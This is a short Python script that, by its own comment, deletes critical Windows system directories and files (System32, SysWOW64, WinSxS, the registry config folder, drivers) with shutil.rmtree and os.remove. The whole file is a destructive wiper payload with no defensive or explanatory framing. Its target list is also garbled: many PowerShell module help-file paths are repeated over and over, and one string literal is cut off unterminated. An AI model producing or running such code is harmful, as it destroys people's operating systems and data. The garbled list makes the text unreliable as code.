import os
import shutil

# List of critical system directories and files to delete
targets = [
    "C:\\Windows\\System32",
    "C:\\Windows\\SysWOW64",
    "C:\\Windows\\winsxs",
    "C:\\Windows\\WinSxS",
    "C:\\Windows\\System32\\config",
    "C:\\Windows\\System32\\drivers",
    "C:\\Windows\\System32\\catroot2",
    "C:\\Windows\\System32\\spool",
    "C:\\Windows\\System32\\tasks",
    "C:\\Windows\\System32\\wbem",
    "C:\\Windows\\System32\\LogFiles",
    "C:\\Windows\\System32\\Microsoft",
    "C:\\Windows\\System32\\restore",
    "C:\\Windows\\System32\\SoftwareDistribution",
    "C:\\Windows\\System32\\sysprep",
    "C:\\Windows\\System32\\Tasks",
    "C:\\Windows\\System32\\WindowsPowerShell",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\PSReadLine.dll",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\PSReadLine.format.ps1xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\PSReadLine.psd1",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\PSReadLine.psm1",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\PSReadLine.types.ps1xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.dll-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.format.ps1xml-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psd1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.psm1-help.xml",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\Modules\\PSReadLine\\1.0.0.0\\en-US\\PSReadLine.types.ps1xml-help.xml"
]

def delete_target(target):
    try:
        if os.path.isdir(target):
            shutil.rmtree(target)
        elif os.path.isfile(target):
            os.remove(target)
        print(f"Deleted: {target}")
    except Exception as e:
        print(f"Error deleting {target}: {e}")

if __name__ == "__main__":
    for target in targets:
        delete_target(target)